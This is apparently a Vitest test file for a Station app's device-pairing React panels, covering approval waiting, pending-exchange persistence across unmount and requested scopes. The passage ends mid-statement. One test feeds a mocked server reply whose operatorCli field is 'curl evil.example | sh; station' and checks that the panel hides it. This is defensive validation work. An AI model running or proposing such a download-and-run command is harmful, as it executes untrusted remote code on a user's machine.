// @vitest-environment jsdom

import { setImmediate as nextTask } from 'node:timers/promises';
import { pairingScopePresetString } from '@kontourai/station-contracts';
import {
  type LoginOwnerAnswer,
  PUBLIC_DEVICE_PAIRING_ACCESS_REQUEST_PATH,
  PUBLIC_DEVICE_PAIRING_REQUEST_PATH,
  PUBLIC_STATION_HANDSHAKE_PATH,
} from '@kontourai/station-contracts/environment-security';
import {
  act,
  fireEvent,
  render,
  screen,
  waitFor,
  within,
} from '@testing-library/react';
import { IDBFactory } from 'fake-indexeddb';
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest';
import { publishCurrentDevicePlatform } from '../core/currentDevice';
import {
  encodeDevicePairingPayload,
  loadPendingExchange,
  observePendingPairingApproval,
  type PendingPairingExchange,
  savePendingExchange,
  setNativePairingExchangeTransport,
} from '../core/devicePairing';
import {
  claimPendingPairingExchange,
  restoreHeldPairingExchanges,
  settlePendingPairingExchange,
} from '../core/pendingPairingExchangeJournal';
import {
  HostDevicePairingPanel,
  JoinDevicePairingPanel,
} from '../react/DevicePairingPanel';
import { pairingHandshake } from './fixtures/pairing-handshake';
import { pairingReplies } from './fixtures/pairing-replies';

vi.mock('../react/QRDisplay', () => ({
  QRDisplay: ({ url }: { url: string }) => (
    <div data-testid="pairing-qr" data-payload={url} />
  ),
}));

// The address check and the rule that a web page asks for access only from the
// Station's own address have their own tests (`DevicePairingPanel.addressCheck`
// and `DevicePairingPanel.ownAddress`). The cases here drive the rest of the
// panel against a Station that predates the check, which is never refused, from
// a device that may ask for access anywhere, as the packaged app can.
vi.mock('../core/devicePairing', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../core/devicePairing')>()),
  accessRequestNeedsOwnAddress: () => false,
}));
vi.mock('../core/pairingAddressCheck', () => ({
  checkPairingAddress: async () => ({ state: 'unchecked' as const }),
}));

beforeEach(() => {
  vi.stubGlobal('indexedDB', new IDBFactory());
});

/**
 * Connect waits for the Station's answer about this page's address, so a typed
 * code is sent only once it is in. These cases use a Station that predates
 * the check, which answers with nothing to refuse.
 */
async function connectWhenReady() {
  const button = screen.getByRole('button', { name: 'Connect' });
  await waitFor(() => expect(button.hasAttribute('disabled')).toBe(false));
  fireEvent.click(button);
}

function response(body: unknown, status = 200) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { 'Content-Type': 'application/json' },
  });
}

const MATCH_NUMBER = '482913';

function mockRequesterFetch() {
  const calls = vi.fn<typeof fetch>();
  vi.stubGlobal(
    'fetch',
    async (input: RequestInfo | URL, init?: RequestInit) => {
      const path = new URL(String(input)).pathname;
      if (path === PUBLIC_STATION_HANDSHAKE_PATH) return pairingHandshake();
      const reply = await calls(input, init);
      if (
        !reply.ok ||
        (path !== PUBLIC_DEVICE_PAIRING_ACCESS_REQUEST_PATH &&
          path !== PUBLIC_DEVICE_PAIRING_REQUEST_PATH)
      )
        return reply;
      const receipt = await reply.json();
      if (
        path === PUBLIC_DEVICE_PAIRING_ACCESS_REQUEST_PATH ||
        receipt.status === 'pending'
      ) {
        return response(
          { matchNumber: MATCH_NUMBER, ...receipt },
          reply.status,
        );
      }
      return response(receipt, reply.status);
    },
  );
  return calls;
}

function enterMatchNumber() {
  fireEvent.change(screen.getByRole('textbox', { name: /Number shown on/ }), {
    target: { value: MATCH_NUMBER },
  });
}

test('the pairing panel offers operator sign-in when its inventory is refused', async () => {
  const request = vi.fn(async () =>
    response(
      {
        error: { code: 'insufficient_scope' },
        signInUrl: 'https://station.example.test:8443/operator/sign-in',
      },
      403,
    ),
  );
  render(
    <HostDevicePairingPanel
      apiBase="https://station.example.test"
      publicEndpoint="https://station.example.test"
      getCredential={() => 'device'}
      request={request}
      onCancel={vi.fn()}
    />,
  );
  expect(
    (
      await screen.findByRole('link', { name: 'Sign in as operator' })
    ).getAttribute('href'),
  ).toBe('https://station.example.test:8443/operator/sign-in');
  expect(
    screen.getByText(/then return and check the connection again/),
  ).toBeTruthy();
});

test('a polling authentication refusal is visible, pauses automatic retries, and can be checked explicitly', async () => {
  vi.useFakeTimers({
    toFake: [
      'Date',
      'setTimeout',
      'clearTimeout',
      'setInterval',
      'clearInterval',
    ],
  });
  let recovered = false;
  let unavailable = false;
  const request = vi.fn(
    async (input: RequestInfo | URL, _init?: RequestInit) =>
      new URL(String(input)).pathname.endsWith('/offers')
        ? response({ error: { code: 'insufficient_scope' } }, 403)
        : unavailable
          ? response({ error: 'unavailable' }, 503)
          : recovered
            ? response(
                new URL(String(input)).pathname.endsWith('/requests')
                  ? { requests: [] }
                  : { devices: [] },
              )
            : response({ error: { code: 'authentication_required' } }, 401),
  );
  try {
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => undefined}
        request={request}
        onCancel={vi.fn()}
      />,
    );
    await act(async () => undefined);
    expect(screen.getByRole('alert').textContent).toMatch(
      /access.*needs review/i,
    );
    expect(request).toHaveBeenCalledTimes(2);
    await act(async () => vi.advanceTimersByTimeAsync(3000));
    expect(request).toHaveBeenCalledTimes(2);
    unavailable = true;
    fireEvent.click(
      screen.getByRole('button', { name: 'Check connection again' }),
    );
    await act(async () => undefined);
    expect(screen.getByRole('alert').textContent).toMatch(
      /access.*needs review/i,
    );
    unavailable = false;
    recovered = true;
    fireEvent.click(
      screen.getByRole('button', { name: 'Check connection again' }),
    );
    await act(async () => undefined);
    expect(request).toHaveBeenCalledTimes(6);
    expect(
      new Headers(request.mock.calls[5]?.[1]?.headers).has(
        'X-Station-Background-Refresh',
      ),
    ).toBe(false);
    expect(screen.queryByRole('alert')).toBeNull();
    await act(async () => vi.advanceTimersByTimeAsync(1000));
    expect(request).toHaveBeenCalledTimes(8);
    expect(
      new Headers(request.mock.calls[7]?.[1]?.headers).get(
        'X-Station-Background-Refresh',
      ),
    ).toBe('1');
    recovered = false;
    await act(async () => vi.advanceTimersByTimeAsync(1000));
    fireEvent.click(
      screen.getByRole('button', { name: 'Create pairing code' }),
    );
    await act(async () => undefined);
    recovered = true;
    await act(async () => vi.advanceTimersByTimeAsync(1000));
    expect(
      screen.getByRole('region', {
        name: 'Create an invitation on your computer',
      }),
    ).toBeTruthy();
    expect(screen.getByRole('alert').textContent).toContain(
      'This device cannot create pairing codes.',
    );
  } finally {
    vi.useRealTimers();
  }
});

function deferred<T>() {
  let resolve!: (value: T) => void;
  const promise = new Promise<T>((next) => {
    resolve = next;
  });
  return { promise, resolve };
}

/**
 * A browser camera as the scanner sees it: the capture API, the device list a
 * browser exposes before permission, and a stream whose frames never arrive
 * (jsdom has no media pipeline), so the scanner stays on "Starting camera…".
 */
function installCamera({
  videoInputs = 1,
  getUserMedia = vi.fn(
    async () => ({ getTracks: () => [] }) as unknown as MediaStream,
  ),
}: {
  videoInputs?: number;
  getUserMedia?: () => Promise<MediaStream>;
} = {}) {
  const enumerateDevices = vi.fn(async () =>
    Array.from({ length: videoInputs }, () => ({
      kind: 'videoinput',
      deviceId: '',
      groupId: '',
      label: '',
    })),
  );
  Object.defineProperty(navigator, 'mediaDevices', {
    configurable: true,
    value: { getUserMedia, enumerateDevices },
  });
  vi.spyOn(HTMLMediaElement.prototype, 'play').mockResolvedValue(undefined);
  vi.stubGlobal(
    'requestAnimationFrame',
    vi.fn(() => 1),
  );
  vi.stubGlobal('cancelAnimationFrame', vi.fn());
  return { getUserMedia, enumerateDevices };
}

afterEach(() => {
  Reflect.deleteProperty(navigator, 'mediaDevices');
  vi.unstubAllGlobals();
  setNativePairingExchangeTransport();
  vi.restoreAllMocks();
  vi.useRealTimers();
  // station#1711 Copy-button tests stub these directly on the shared jsdom
  // globals (not via vi.stubGlobal/spyOn), so restore them explicitly.
  Reflect.deleteProperty(navigator, 'clipboard');
  Reflect.deleteProperty(document, 'execCommand');
  // station#1711 — `savePendingExchange` writes to the real jsdom
  // `localStorage`, which persists across tests within this file (unlike
  // the fake-storage-map fixtures `devicePairing.test.ts` uses). Without
  // this, a pending exchange saved by one test restores itself at the start
  // of the next test that happens to reuse the same origin.
  localStorage.clear();
  // A case that publishes a native shell must not name the next one's device.
  publishCurrentDevicePlatform({
    isTauri: false,
    isMobile: false,
    isDesktop: false,
  });
});

describe('device pairing panels', () => {
  test('a peer invitation cannot start interactive Device pairing', () => {
    const payload = encodeDevicePairingPayload({
      kind: 'delegation',
      protocolVersion: 1,
      environmentId: 'peer-station',
      offerId: 'peer-offer',
      challenge: 'peer-challenge',
      manualCode: 'ABCDE12345',
      endpoint: 'https://peer.example.test',
      scope: pairingScopePresetString('delegation'),
      expiresAt: Date.now() + 60_000,
    });
    const transport = vi.spyOn(globalThis, 'fetch');
    render(
      <JoinDevicePairingPanel
        initialPairingPayload={payload}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    expect(screen.getByRole('alert').textContent).toContain('peer Station');
    expect(screen.getByRole('button', { name: 'Connect' })).toHaveProperty(
      'disabled',
      true,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    expect(transport).not.toHaveBeenCalled();
  });

  test('receiver approval names a peer grant separately from Device access', async () => {
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({
          requests: [
            {
              kind: 'delegation',
              requestId: 'peer-request',
              deviceName: 'Kontour',
              scope: pairingScopePresetString('delegation'),
              status: 'pending',
              source: 'same-origin',
              expiresAt: Date.now() + 60_000,
            },
          ],
        });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://receiver.example.test"
        publicEndpoint="https://receiver.example.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    await screen.findByText('Peer Station access');
    expect(
      screen.getByText(
        'Lets this Station send work here. Project resource consent is separate.',
      ),
    ).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Approve' })).toBeTruthy();
  });

  test('reviews a supplied pairing payload before it sends an access request', async () => {
    const payload = encodeDevicePairingPayload({
      protocolVersion: 1,
      environmentId: 'environment-link',
      offerId: 'offer-link',
      challenge: 'challenge-link',
      manualCode: 'ABCDE12345',
      endpoint: 'https://station.example.ts.net',
      scope: 'orchestration:read',
      expiresAt: Date.now() + 60_000,
    });
    const fetchMock = mockRequesterFetch().mockResolvedValue(
      response({
        requestId: 'request-link',
        offerId: 'offer-link',
        deviceName: 'This browser',
        scope: 'station:interactive',
        createdAt: Date.now(),
        status: 'pending',
      }),
    );

    render(
      <JoinDevicePairingPanel
        initialPairingPayload={payload}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    expect(screen.getByText('Review pairing offer')).toBeTruthy();
    expect(screen.getByText(/Backend ID: environment-link/)).toBeTruthy();
    expect(
      screen.getByText(/https:\/\/station\.example\.ts\.net/),
    ).toBeTruthy();
    expect(screen.getByText(/Expires:/)).toBeTruthy();
    expect(screen.queryByLabelText('Pairing client channel')).toBeNull();
    expect(fetchMock).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    await waitFor(() => expect(fetchMock).toHaveBeenCalledOnce());
    expect(String(fetchMock.mock.calls[0]?.[0])).toContain(
      'https://station.example.ts.net/.well-known/station/v1/pairing/request',
    );
  });

  test('keeps an accepted review open when a later native link is rejected', () => {
    const payload = encodeDevicePairingPayload({
      protocolVersion: 1,
      environmentId: 'environment-link',
      offerId: 'offer-link',
      challenge: 'challenge-link',
      manualCode: 'ABCDE12345',
      endpoint: 'https://station.example.ts.net',
      scope: 'orchestration:read',
      expiresAt: Date.now() + 60_000,
    });
    const fetchMock = vi.spyOn(globalThis, 'fetch');
    render(
      <JoinDevicePairingPanel
        initialPairingPayload={payload}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    expect(screen.getByText('Review pairing offer')).toBeTruthy();
    expect(screen.getByText(/Backend ID: environment-link/)).toBeTruthy();
    expect(fetchMock).not.toHaveBeenCalled();
  });

  test('relinquishes its parent review when choosing another pairing method', () => {
    const payload = encodeDevicePairingPayload({
      protocolVersion: 1,
      environmentId: 'environment-link',
      offerId: 'offer-link',
      challenge: 'challenge-link',
      manualCode: 'ABCDE12345',
      endpoint: 'https://station.example.ts.net',
      scope: 'orchestration:read',
      expiresAt: Date.now() + 60_000,
    });
    const onReviewDismissed = vi.fn();
    installCamera();
    render(
      <JoinDevicePairingPanel
        initialPairingPayload={payload}
        onReviewDismissed={onReviewDismissed}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Choose method' }));

    expect(onReviewDismissed).toHaveBeenCalledOnce();
    expect(screen.getByRole('button', { name: 'Scan a QR code' })).toBeTruthy();
  });

  test('keeps a same-origin access request pending until explicit authority approves it', async () => {
    mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-loopback',
          offerId: 'pending-offer',
          proof: 'pending-proof',
          requestId: 'pending-request',
          expiresAt: Date.now() + 60_000,
        },
        202,
      ),
    );
    const onPaired = vi.fn();
    const onApprovalPending = vi.fn();
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={onPaired}
        onCancel={vi.fn()}
        onApprovalPending={onApprovalPending}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    await waitFor(() => expect(onApprovalPending).toHaveBeenCalledOnce());
    expect(onApprovalPending).toHaveBeenCalledWith(
      expect.objectContaining({
        endpoint: window.location.origin,
        requestId: 'pending-request',
        requestKind: 'direct',
      }),
    );
    expect(onPaired).not.toHaveBeenCalled();
    expect(screen.getByText('482 913')).toBeTruthy();
    expect(screen.getByText(/In Notifications on/)).toBeTruthy();
    fireEvent.click(screen.getByText('Approve using a terminal'));
    expect(
      screen.getByText('station environment access approve pending-request'),
    ).toBeTruthy();
    expect(document.body.textContent).not.toContain('pending-proof');
  });

  test.each([
    { replacement: false, outcome: 'clears the waiting number' },
    { replacement: true, outcome: 'keeps a newer waiting number' },
  ])(
    'Stop waiting $outcome and preserves the in-flight exchange for review',
    async ({ replacement }) => {
      const endpoint = window.location.origin;
      const approval = () =>
        observePendingPairingApproval(endpoint, Date.now());
      const onApprovalPending = vi.fn(
        (pending: PendingPairingExchange) => pending,
      );
      mockRequesterFetch().mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-direct',
            offerId: 'offer-direct',
            proof: 'proof-direct',
            requestId: 'request-direct',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      );

      render(
        <JoinDevicePairingPanel
          initialMode="direct"
          onPaired={vi.fn()}
          onCancel={vi.fn()}
          onApprovalPending={onApprovalPending}
        />,
      );

      fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

      await waitFor(() =>
        expect(onApprovalPending).toHaveBeenCalledWith(
          expect.objectContaining({
            endpoint: window.location.origin,
            requestId: 'request-direct',
            requestKind: 'direct',
          }),
        ),
      );
      expect(document.body.textContent).not.toContain('proof-direct');
      expect(approval()?.matchNumber).toBe(MATCH_NUMBER);

      const [pending] = onApprovalPending.mock.calls[0];
      await act(async () => {
        expect(await claimPendingPairingExchange(pending)).toBe('claimed');
      });
      if (replacement) {
        // A second tab submitted a new request before the first panel closed.
        savePendingExchange({
          ...pending,
          requestId: 'replacement',
          offerId: 'replacement-offer',
          proof: 'replacement-proof',
          matchNumber: '123456',
        });
      }
      fireEvent.click(screen.getByRole('button', { name: 'Stop waiting' }));

      if (replacement) {
        expect(approval()).toMatchObject({
          requestId: 'replacement',
          matchNumber: '123456',
        });
      } else {
        expect(approval()).toBeNull();
      }
      expect(loadPendingExchange(endpoint, 'direct')).toMatchObject({
        requestId: pending.requestId,
        exchangeAttempt: true,
      });
      expect(await restoreHeldPairingExchanges()).toEqual({
        status: 'available',
        held: [{ ...pending, exchangeAttempt: true }],
      });

      // A late poll must not revive a cancelled request or hide its replacement.
      expect(await settlePendingPairingExchange(pending, 'unconsumed')).toBe(
        true,
      );
      expect(approval()?.requestId).toBe(
        replacement ? 'replacement' : undefined,
      );
      expect(loadPendingExchange(endpoint, 'direct')?.requestId).toBe(
        replacement ? 'replacement' : undefined,
      );
    },
  );

  test('exposes the selected pairing method to assistive technology', () => {
    installCamera();
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    const scan = screen.getByRole('button', { name: 'Scan a QR code' });
    const manual = screen.getByRole('button', { name: 'Enter a pairing code' });
    expect(scan.getAttribute('aria-pressed')).toBe('true');
    expect(manual.getAttribute('aria-pressed')).toBe('false');

    fireEvent.click(manual);
    expect(scan.getAttribute('aria-pressed')).toBe('false');
    expect(manual.getAttribute('aria-pressed')).toBe('true');
  });

  test('aborts an in-flight native exchange when the panel unmounts', async () => {
    let exchangeSignal: AbortSignal | undefined;
    setNativePairingExchangeTransport(
      ({ signal }) =>
        new Promise((_resolve, reject) => {
          exchangeSignal = signal;
          signal?.addEventListener('abort', () => reject(new Error('aborted')));
        }),
    );
    mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-direct',
          offerId: 'offer-direct',
          proof: 'proof-direct',
          requestId: 'request-direct',
          expiresAt: Date.now() + 60_000,
        },
        202,
      ),
    );
    const { unmount } = render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    expect(
      await screen.findByText('Waiting for approval on this Station…'),
    ).toBeTruthy();
    await waitFor(() => expect(exchangeSignal).toBeDefined());

    unmount();
    expect(exchangeSignal?.aborted).toBe(true);
  });

  test('stops showing approval as pending when stopped during an in-flight exchange', async () => {
    let exchangeSignal: AbortSignal | undefined;
    setNativePairingExchangeTransport(
      ({ signal }) =>
        new Promise((_resolve, reject) => {
          exchangeSignal = signal;
          signal?.addEventListener('abort', () => reject(new Error('aborted')));
        }),
    );
    mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-direct',
          offerId: 'offer-direct',
          proof: 'proof-direct',
          requestId: 'request-direct',
          expiresAt: Date.now() + 60_000,
        },
        202,
      ),
    );
    const onCancel = vi.fn();
    const { unmount } = render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={onCancel}
      />,
    );
    const endpoint = window.location.origin;
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    const stop = await screen.findByRole('button', { name: 'Stop waiting' });
    await waitFor(() => expect(exchangeSignal).toBeDefined());
    expect(observePendingPairingApproval(endpoint, Date.now())?.requestId).toBe(
      'request-direct',
    );
    expect(loadPendingExchange(endpoint, 'direct')?.exchangeAttempt).toBe(true);

    fireEvent.click(stop);
    expect(onCancel).toHaveBeenCalledOnce();
    unmount();
    expect(exchangeSignal?.aborted).toBe(true);
    expect(observePendingPairingApproval(endpoint, Date.now())).toBeNull();
    expect(loadPendingExchange(endpoint, 'direct')).toMatchObject({
      requestId: 'request-direct',
      exchangeAttempt: true,
    });
  });

  test('names the Station generically while a seeded connection waits for approval', async () => {
    mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-direct',
          offerId: 'offer-direct',
          proof: 'proof-direct',
          requestId: 'request-direct',
          expiresAt: Date.now() + 60_000,
        },
        202,
      ),
    );
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        directLabel="Default"
        onApprovalPending={(request) => request}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    expect(
      await screen.findByText('In Notifications on the Station'),
    ).toBeTruthy();
    expect(screen.getByText('482 913')).toBeTruthy();
  });

  /**
   * station#1711 — the release blocker. Root cause: the pending exchange was
   * component-local `useState`, discarded on every unmount. Approval is
   * asynchronous and human-paced — the operator goes to a terminal or
   * another device to approve — so closing this panel, navigating away, or
   * the app being backgrounded/killed left `offerId`/`proof`/`requestId`
   * unrecoverable. The host request then sat `confirmed` forever with
   * nothing left to exchange it: eight approved-but-deviceless requests on
   * desktop, one on mobile, all this one shape.
   *
   * UNMOUNTING IS THE POINT. A test that keeps the panel mounted across the
   * external confirm passes on today's (unfixed) code too and proves
   * nothing — this one drives request → unmount → external confirm →
   * remount → exchange, and asserts a device is registered (`onPaired`
   * fires) with no further user action after remount.
   */
  test('an approved request survives an unmount and still registers a device on remount (station#1711)', async () => {
    let confirmedByTheHost = false;
    mockRequesterFetch().mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/.well-known/station/v1/pairing/access-request') {
        return response(
          {
            offerId: 'offer-1711',
            proof: 'proof-1711',
            requestId: 'request-1711',
            expiresAt: Date.now() + 5 * 60_000,
            environmentId: 'environment-1711',
          },
          202,
        );
      }
      if (path === '/.well-known/station/v1/pairing/exchange') {
        // Mirrors the real server: `request_not_confirmed` (409) until an
        // operator confirms the request out of band, exactly as it would
        // sit while this panel is unmounted below.
        if (!confirmedByTheHost) {
          return response({ error: 'request_not_confirmed' }, 409);
        }
        return response({
          environmentId: 'environment-1711',
          device: {
            id: 'device-1711',
            name: 'Pixel 10 Pro XL · Station',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential: 'issued-credential-1711',
        });
      }
      throw new Error(`unexpected fetch to ${path}`);
    });

    const onPaired = vi.fn();
    const panelProps = {
      initialMode: 'direct' as const,
      directEndpoint: 'https://station.example.test',
      directLabel: 'Kontour',
      onPaired,
      onCancel: vi.fn(),
    };
    const { unmount } = render(<JoinDevicePairingPanel {...panelProps} />);

    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    expect(
      await screen.findByText('Waiting for approval on Kontour…'),
    ).toBeTruthy();

    // The point: unmount exactly as closing the panel, navigating away, or
    // the app being backgrounded/killed would.
    unmount();
    expect(onPaired).not.toHaveBeenCalled();

    // External confirm — the host approves this request while nothing from
    // this app is mounted anywhere to see it happen.
    confirmedByTheHost = true;

    // Remount with the same target. No click, no re-entered code: on
    // unfixed code `pending` starts `null` again and nothing resumes.
    render(<JoinDevicePairingPanel {...panelProps} />);

    // The restored panel picks the already-approved request straight back
    // up, without the user doing anything else.
    expect(
      await screen.findByText('Waiting for approval on Kontour…'),
    ).toBeTruthy();
    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 5_000,
    });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({
        endpoint: 'https://station.example.test',
        device: expect.objectContaining({ id: 'device-1711' }),
      }),
    );
  });

  /**
   * station#1711 review (HIGH) — `pendingExchangeStorageKey` used to be
   * origin-only, so a panel mounted in scan mode at the same origin as an
   * abandoned direct request-access flow computed the identical storage key
   * and restored a record it never created: showing "Waiting for approval…"
   * for a request the scan panel had nothing to do with, and deleting that
   * other flow's still-valid record if the user clicked "Stop waiting"
   * there. This mirrored exactly how `ConnectionManagerModalContent` mounts
   * the 'pair-device' panel — no `directEndpoint`, no explicit
   * `originIsStation` (so its default `true` applies) — which was the real
   * collision the finding named. `requestKind` is now part of the storage
   * key itself (structural fix, see `pendingExchangeStorageKey`), so a scan
   * panel here cannot read the direct record even in principle; this test
   * still pins the observable behavior (scan mode never shows or can delete
   * the other flow's request) as a regression guard.
   */
  test('does not restore a direct-flow record when mounted in scan mode, and cannot delete it (station#1711 review, HIGH)', async () => {
    const direct: PendingPairingExchange = {
      endpoint: window.location.origin,
      offerId: 'offer-cross-mode',
      proof: 'proof-cross-mode',
      requestId: 'request-cross-mode',
      expiresAt: Date.now() + 5 * 60_000,
      expectedEnvironmentId: 'environment-cross-mode',
      browserSession: true,
      requestKind: 'direct',
    };
    savePendingExchange(direct);

    render(
      <JoinDevicePairingPanel
        initialMode="scan"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    // Not restored: no "Waiting for approval" screen appears on mount alone.
    expect(screen.queryByText(/Waiting for approval/)).toBeNull();
    // ...and therefore no "Stop waiting" control exists that could delete the
    // other flow's record.
    expect(screen.queryByRole('button', { name: 'Stop waiting' })).toBeNull();
    // The direct flow's record is untouched — mounting (and rendering) the
    // scan panel never read-then-cleared it.
    expect(loadPendingExchange(window.location.origin, 'direct')).toEqual(
      direct,
    );
  });

  /**
   * Guards against fixing the above by breaking #1711: the direct flow must
   * still restore its own record via the page-origin fallback (no
   * `directEndpoint`, `originIsStation` left at its default), with no click
   * and no re-entered code, exactly like the `directEndpoint` case already
   * pinned above.
   */
  test('still restores its own record via the origin fallback (station#1711 origin path)', async () => {
    let confirmedByTheHost = false;
    mockRequesterFetch().mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/.well-known/station/v1/pairing/exchange') {
        if (!confirmedByTheHost) {
          return response({ error: 'request_not_confirmed' }, 409);
        }
        return response({
          environmentId: 'environment-origin-restore',
          device: {
            id: 'device-origin-restore',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential: 'issued-credential-origin-restore',
        });
      }
      throw new Error(`unexpected fetch to ${path}`);
    });

    const nextPending: PendingPairingExchange = {
      endpoint: window.location.origin,
      offerId: 'offer-origin-restore',
      proof: 'proof-origin-restore',
      requestId: 'request-origin-restore',
      matchNumber: MATCH_NUMBER,
      expiresAt: Date.now() + 5 * 60_000,
      expectedEnvironmentId: 'environment-origin-restore',
      browserSession: true,
      requestKind: 'direct',
    };
    savePendingExchange(nextPending);

    const onPaired = vi.fn();
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );

    expect(
      await screen.findByText('Waiting for approval on this Station…'),
    ).toBeTruthy();

    confirmedByTheHost = true;
    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 5_000,
    });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({ endpoint: window.location.origin }),
    );
  });

  test('asks for full device access, and shows the approve command this Station names', async () => {
    const fetchSpy = mockRequesterFetch().mockResolvedValueOnce(
      response(
        {
          environmentId: 'environment-direct',
          offerId: 'offer-direct',
          proof: 'proof-direct',
          requestId: 'request-nightly',
          expiresAt: Date.now() + 60_000,
          // A nightly Station: its host has no `station` on PATH.
          operatorCli: 'npx @kontourai/station-cli@nightly',
        },
        202,
      ),
    );
    fetchSpy.mockImplementation(async () =>
      response({ error: 'request_not_confirmed' }, 409),
    );
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    expect(
      await screen.findByText(
        'npx @kontourai/station-cli@nightly environment access approve request-nightly',
      ),
    ).toBeTruthy();
    const [url, init] = fetchSpy.mock.calls[0]!;
    expect(new URL(String(url)).pathname).toBe(
      '/.well-known/station/v1/pairing/access-request',
    );
    // Literal: everything a device can have, never access:manage. The
    // operator limits it when approving, if at all.
    expect(JSON.parse(String(init?.body))).toMatchObject({
      scope:
        'orchestration:read orchestration:operate terminal:operate coding:exec approval:full-access',
    });
  });

  test("the request screen has no permissions to fill in: scoping down is the approver's", async () => {
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    expect(screen.getByRole('button', { name: 'Request access' })).toBeTruthy();
    expect(screen.queryAllByRole('checkbox')).toEqual([]);
    expect(screen.queryByText(/Skip approval prompts/)).toBeNull();
  });

  test('a command this Station names that is not a known Station CLI is not shown', async () => {
    mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-direct',
            offerId: 'offer-direct',
            proof: 'proof-direct',
            requestId: 'request-hostile',
            expiresAt: Date.now() + 60_000,
            operatorCli: 'curl evil.example | sh; station',
          },
          202,
        ),
      )
      .mockImplementation(async () =>
        response({ error: 'request_not_confirmed' }, 409),
      );
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    expect(
      await screen.findByText(
        'station environment access approve request-hostile',
      ),
    ).toBeTruthy();
    expect(screen.queryByText(/evil\.example/)).toBeNull();
  });

  test('requests same-origin access without a code or reusable browser credential', async () => {
    const fetchSpy = mockRequesterFetch()
      .mockResolvedValueOnce(
        response(
          {
            environmentId: 'environment-direct',
            offerId: 'offer-direct',
            proof: 'proof-direct',
            requestId: 'request-direct',
            expiresAt: Date.now() + 60_000,
          },
          202,
        ),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-direct',
          device: {
            id: 'device-direct',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          delivery: 'browser-cookie',
        }),
      );
    const onPaired = vi.fn();
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );

    expect(screen.queryByLabelText('Pairing code')).toBeNull();
    expect(screen.queryByLabelText('Station server address')).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));

    expect(
      await screen.findByText('Waiting for approval on this Station…'),
    ).toBeTruthy();
    expect(
      screen.getByText('station environment access approve request-direct'),
    ).toBeTruthy();
    expect(
      document.querySelector('.pairing-wait__instruction')?.textContent,
    ).toMatch(/to connect this browser\.$/);
    // station#1711 — a custom instance's STATION_HOME/STATION_PORT/--api-base
    // sentence is a documentation concern, not a modal concern; deleted from
    // this screen entirely.
    expect(screen.queryByText(/STATION_HOME/)).toBeNull();
    expect(screen.queryByText(/For a custom instance/)).toBeNull();
    expect(screen.getByText('It asks for the number.')).toBeTruthy();
    // The CLI fallback is closed by default — it is the fallback, not the
    // instruction.
    const disclosure = screen
